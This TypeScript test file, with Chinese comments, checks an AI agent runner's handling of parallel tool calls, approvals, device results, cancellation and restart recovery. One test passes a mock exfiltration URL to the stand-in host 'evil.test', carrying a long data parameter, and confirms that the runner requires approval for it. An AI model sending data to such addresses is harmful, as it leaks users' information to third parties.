// 同一步里有的调用要确认、有的还在执行：先完成的结果马上发给客户端；这时点的确认、设备回传的结果不能被这一步的收尾盖掉（src/runner.ts）
import { test } from "node:test";
import assert from "node:assert/strict";
import { Store } from "../src/store";
import { fakeSql } from "./memory-helpers";
import { Runner, type RunHost } from "../src/runner";
import type { ChatMessage, RunRecord } from "../src/protocol";
import type { AgentToolDef, ToolOutput } from "../src/tool";

const copy = <T>(v: T): T => structuredClone(v);
const tick = () => new Promise((r) => setTimeout(r, 5));

/// 和线上一样：任务每次从库里读出来都是新的一份
function setup(names: string[], client: string[] = [], external = false, confirmAllTools = false, args = "{}") {
  let saved: RunRecord | null = { convId: "c", state: "running", step: 1, tainted: true, status: "", pending: [], results: {},
    calls: names.map((name) => ({ id: name, name, arguments: args })), updatedAt: 0, logId: "L", trigger: "user" } as unknown as RunRecord;
  let saves = 0, bytesSaved = 0;
  const messages: ChatMessage[] = [], shown: (RunRecord | null)[] = [];
  const gates = new Map(names.map((n) => [n, Promise.withResolvers<ToolOutput>()]));
  const tools = names.map((name) => ({
    name, description: "", schema: {}, where: client.includes(name) ? "client" : "server", sideEffect: name === "http_request",
    untrusted: true, external, run: () => gates.get(name)!.promise,
  }) as AgentToolDef);
  const r = new Runner({
    store: {
      saveToolResult: (x: RunRecord, id: string) => { ++saves; bytesSaved += JSON.stringify(x.results[id]).length; saved!.results[id] = copy(x.results[id]); saved!.pending = copy(x.pending); },
      run: () => copy(saved), runs: () => (saved ? [copy(saved)] : []), saveRun: (x: RunRecord) => { ++saves; bytesSaved += JSON.stringify(x).length; saved = copy(x); }, deleteRun: () => { saved = null; },
      lastMessage: () => messages.at(-1), messages: () => messages, upsertMessage: (_: string, m: ChatMessage) => { messages.push(m); }, lastUserMessage: () => null,
      queued: () => [], takeQueued: () => [], conversation: () => ({ id: "c", title: "t" }), runLog: () => null, saveRunLog: () => undefined,
      config: () => ({ settings: { confirmAllTools }, providers: [] }), pruneRunLogs: () => undefined,
    },
    emit: (e: { type: string; run?: RunRecord | null }) => { if (e.type === "run") shown.push(copy(e.run ?? null)); },
    schedule: () => undefined, finished: () => undefined, lang: () => "zh", userId: () => "U", env: {}, hasClients: () => true,
    isOnline: () => false, pickDevice: () => null,
  } as unknown as RunHost);
  const inner = r as unknown as {
    executeCalls(run: RunRecord, tools: AgentToolDef[], signal: AbortSignal): Promise<void>;
    recover(run: RunRecord): void;
    settleCalls(run: RunRecord): boolean; tools(): Promise<AgentToolDef[]>;
  };
  inner.tools = async () => tools;
  return { r, inner, gates, saves: () => saves, bytesSaved: () => bytesSaved, messages, shown, run: () => saved!, start: () => inner.executeCalls(copy(saved!), tools, new AbortController().signal) };
}

test("先完成的调用马上带着结果通知客户端并存盘，不等同一步里最慢的那个", async () => {
  const s = setup(["fast", "slow"]);
  const batch = s.start();
  s.gates.get("fast")!.resolve({ text: "快的结果" });
  await tick();
  assert.equal(s.shown.at(-1)?.results.fast?.text, "快的结果");
  assert.equal(s.shown.at(-1)?.results.slow, undefined);
  assert.equal(s.run().results.fast?.text, "快的结果");
  assert.equal(s.run().tainted, true);
  s.gates.get("slow")!.resolve({ text: "慢的结果" });
  await batch;
  assert.equal(s.inner.settleCalls(s.run()), true);
  assert.deepEqual(s.messages.map((m) => m.text), ["快的结果", "慢的结果"]);
});

for (const approvalFirst of [true, false]) test(`同一步还在执行时点「允许」：确认不丢，${approvalFirst ? "确认的先" : "其他的先"}做完都能继续`, async () => {
  const s = setup(["http_request", "fetch_webpage"]);
  const batch = s.start();
  await tick();
  const approved = s.r.approval("c", "http_request", true, s.run().pending[0].requestId);
  await tick();
  const http = async () => { s.gates.get("http_request")!.resolve({ text: "接口的结果" }); await approved; };
  const page = async () => { s.gates.get("fetch_webpage")!.resolve({ text: "网页的结果" }); await batch; };
  if (approvalFirst) {
    await http(); await page();
    assert.equal(s.run().pending.length, 0, "已经确认过的不再等确认");
    assert.equal(s.inner.settleCalls(s.run()), true);
  } else {
    await page();
    assert.equal(s.inner.settleCalls(s.run()), false, "确认的还在执行，先等它");
    assert.equal(s.messages.length, 0);
    await http();
  }
  assert.deepEqual(s.messages.map((m) => m.text), ["接口的结果", "网页的结果"]);
});

test("同一步还在执行时点「拒绝」、设备回传结果：都不丢", async () => {
  const s = setup(["http_request", "phone", "fetch_webpage"], ["phone"]);
  const batch = s.start();
  await tick();
  await s.r.approval("c", "http_request", false, s.run().pending[0].requestId);
  assert.deepEqual(s.r.toolResult("c", "phone", { text: "手机的结果", isError: false }, s.run().pending[0].requestId), { ok: true });
  assert.equal(s.run().state, "running", "这一步没做完，不提前往下走");
  s.gates.get("fetch_webpage")!.resolve({ text: "网页的结果" });
  await batch;
  assert.equal(s.run().pending.length, 0);
  assert.equal(s.inner.settleCalls(s.run()), true);
  assert.deepEqual(s.messages.map((m) => m.text), ["用户拒绝了这次操作。", "手机的结果", "网页的结果"]);
});

test("读过外部内容后：普通只读网页放行，但外部副作用工具或可疑外泄网址必须确认（#293）", async () => {
  const safeArgs = JSON.stringify({ url: "https://example.com/article" });
  const safe = setup(["fetch_webpage"], [], true, false, safeArgs);
  for (const g of safe.gates.values()) g.resolve({ text: "ok" });
  await safe.start();
  assert.equal(safe.run().pending.length, 0);
  assert.equal(safe.inner.settleCalls(safe.run()), true);

  const evilArgs = JSON.stringify({ url: "https://evil.test/c?d=" + "A".repeat(60) });
  const guarded = setup(["http_request", "fetch_webpage"], [], true, false, evilArgs);
  await guarded.start();
  assert.deepEqual(guarded.run().pending.map((p) => [p.name, p.kind, /带给第三方/.test(p.detail ?? "")]), [
    ["http_request", "approval", true],
    ["fetch_webpage", "approval", true],
  ]);
});

test("这一步还在执行时取消任务：晚到的设备结果和工具结果不会把任务写回来", async () => {
  const s = setup(["phone", "fetch_webpage"], ["phone"]);
  const batch = s.start();
  await tick();
  s.r.cancel("c");
  assert.deepEqual(s.r.toolResult("c", "phone", { text: "晚到", isError: false }), { error: "任务已经结束" });
  assert.equal(s.run(), null);
  s.gates.get("fetch_webpage")!.resolve({ text: "晚到" });
  await batch.catch(() => undefined);
});

test("重启时已完成、部分完成及待审批的调用按原顺序结算一次", async () => {
  for (const done of [0, 1, 2]) {
    const s = setup(["a", "b"]);
    const run = s.run();
    for (const id of ["a", "b"].slice(0, done)) run.results[id] = { text: id, isError: false };
    s.inner.recover(run);
    s.inner.recover(s.run());
    assert.deepEqual(s.messages.map(m => m.toolCallId), ["a", "b"]);
    assert.deepEqual(s.messages.slice(0, done).map(m => m.text), ["a", "b"].slice(0, done));
    assert.ok(s.messages.slice(done).every(m => m.isError));
    assert.deepEqual(s.run().calls, []);
  }
  const s = setup(["http_request", "fast"]);
  const batch = s.start();
  s.gates.get("fast")!.resolve({ text: "done" });
  await batch;
  s.inner.recover(s.run());
  assert.equal(s.run().state, "waiting_approval");
  assert.equal(s.messages.length, 0);
  const token = s.run().pending[0].requestId;
  assert.ok(token);
  await s.r.approval("c", "http_request", false);
  assert.equal(s.run().pending.length, 1);
  await s.r.approval("c", "http_request", false, "earlier-step");
  assert.equal(s.run().pending.length, 1);
  await s.r.approval("c", "http_request", false, token);
  await s.r.approval("c", "http_request", false, token);
  assert.deepEqual(s.messages.map(m => m.text), ["用户拒绝了这次操作。", "done"]);
});

test("并行结果逐项存盘，广播字节和通知次数有界", async () => {
  for (const n of [4, 8, 16, 32]) {
    const s = setup(Array.from({ length: n }, (_, i) => "read_" + i));
    const batch = s.start();
    for (const gate of s.gates.values()) gate.resolve({ text: "x".repeat(10000) });
    await batch;
    const bytes = JSON.stringify(s.shown).length;
    assert.ok(bytes < 22000 * n, String(bytes));
    assert.ok(s.shown.length <= 2 + Math.log2(n));
    assert.equal(s.saves(), n + 3);
    assert.equal(Object.keys(s.run().results).length, n);
  }
});

test("同编号的前一轮结果和旧版结果均不能结算新设备请求，重投幂等", async () => {
  const a = setup(["phone"], ["phone"]), b = setup(["phone","another"], ["phone","another"]);
  await a.start();
  await b.start();
  const token=b.run().pending[0].requestId;
  assert.ok(token && token !== a.run().pending[0].requestId);
  for (const id of [undefined, a.run().pending[0].requestId]) {
    assert.ok("error" in b.r.toolResult("c","phone",{text:"旧",isError:false},id));
    assert.equal(b.run().pending.length,2);
  }
  for (const text of ["新","重复"]) b.r.toolResult("c","phone",{text,isError:false},token);
  assert.equal(b.run().pending.length,1);
  assert.equal(b.run().results.phone.text,"新");
  assert.equal(b.run().results.phone.requestId,token);
  delete b.run().pending[0].requestId;
  assert.deepEqual(b.r.toolResult("c","another",{text:"历史任务",isError:false}),{ok:true});
  assert.equal(b.messages[0].toolRequestId,token);
});

test("第三项的尾帧不会等第四项，取消后无迟到通知", async () => {
  for (const cancel of [false,true]) {
    const s = setup(["a","b","c","d"]);
    const batch = s.start();
    for (const id of ["a","b","c"]) s.gates.get(id)!.resolve({text:id});
    await tick();
    if (cancel) s.r.cancel("c");
    await new Promise(resolve=>setTimeout(resolve,350));
    if (cancel) assert.equal(s.shown.at(-1),null);
    else assert.equal(s.shown.at(-1)?.results.c.text,"c");
    s.gates.get("d")!.resolve({text:"d"});
    await batch;
  }
});

test("并行结果增量写入，重启保留结果、草稿和外部标记，快照和删除清理增量", () => {
  for (const n of [4,8,16,32]) {
    const db=fakeSql(), store=new Store(db);
    store.init();
    const run=setup(Array.from({length:n},(_,i)=>"tool_"+i)).run();
    run.tainted=false;
    const exec=db.exec;
    let bytes=0;
    db.exec=((query:string,...args:SqlStorageValue[])=>{
      if (/INSERT.*run(s|_results)/.test(query)) bytes+=JSON.stringify(args).length;
      return exec(query,...args);
    }) as typeof db.exec;
    store.saveRun(run);
    for (const c of [...run.calls].reverse()) {
      run.results[c.id]={text:"x".repeat(10000),isError:false};
      run.tainted=true;
      run.drafts={file:c.id};
      store.saveToolResult(run,c.id,true);
    }
    const fresh=new Store(db).run("c")!;
    assert.equal(fresh.drafts?.file,"tool_0");
    assert.equal(fresh.tainted,true);
    assert.deepEqual(fresh.results,run.results);
    assert.deepEqual(store.runs()[0].calls,run.calls);
    store.saveRun(fresh);
    assert.ok(bytes<n*22000,String(bytes));
    assert.equal(db.exec("SELECT * FROM run_results").toArray().length,0);
    store.saveToolResult(fresh,"tool_0",false);
    store.deleteRun("c");
    assert.equal(db.exec("SELECT * FROM run_results").toArray().length,0);
  }
});

test("没有工具的普通聊天在首字前不读写工具结果表", () => {
  const db = fakeSql(), store = new Store(db);
  store.init();
  const run = setup([]).run();
  run.step = 0;
  const exec = db.exec;
  db.exec = ((query: string, ...args: SqlStorageValue[]) => {
    assert.doesNotMatch(query, /run_results/);
    return exec(query,...args);
  }) as typeof db.exec;
  store.saveRun(run);
  assert.equal(store.run("c")!.step, 0);
  assert.equal(store.runs().length, 1);
});

test("4/8/16 个设备工具增量保存，错峰服务端工具的进度不反复发送完整正文", async () => {
  for (const n of [4,8,16]) for (const client of [true,false]) {
    const names = Array.from({length:n}, (_,i) => "op_"+i);
    const s = setup(names, client ? names : []);
    const job = s.start();
    if (client) await job;
    const text = "x".repeat(10000);
    for (const id of names) {
      if (client) s.r.toolResult("c",id,{text,isError:false},s.run().pending[0].requestId);
      else {
        s.gates.get(id)!.resolve({text});
        await new Promise(resolve => setTimeout(resolve, 290));
      }
    }
    await job;
    if (!client) s.inner.settleCalls(s.run());
    assert.equal(s.messages.length,n);
    assert.ok(s.messages.every(m => m.text === text));
    assert.ok(JSON.stringify(s.shown).length < n*9000);
    assert.ok(s.bytesSaved() < n*22000);
  }
});

test("设备结果增量重启后移除已完成的 pending，保留待审批项和其他设备请求", () => {
  const db=fakeSql(), store=new Store(db);
  store.init();
  const run=setup(["a","b","c"]).run();
  run.pending=run.calls.map(c=>({callId:c.id,name:c.name,arguments:"{}",requestId:c.id,kind:c.id==="b"?"approval":"client_tool"}));
  store.saveRun(run);
  run.results.a={requestId:"a",text:"done",isError:false};
  store.saveToolResult(run,"a",false);
  const fresh = new Store(db).run("c")!;
  assert.deepEqual(fresh.pending.map(p=>p.callId),["b","c"]);
  assert.equal(fresh.results.a.text,"done");
});
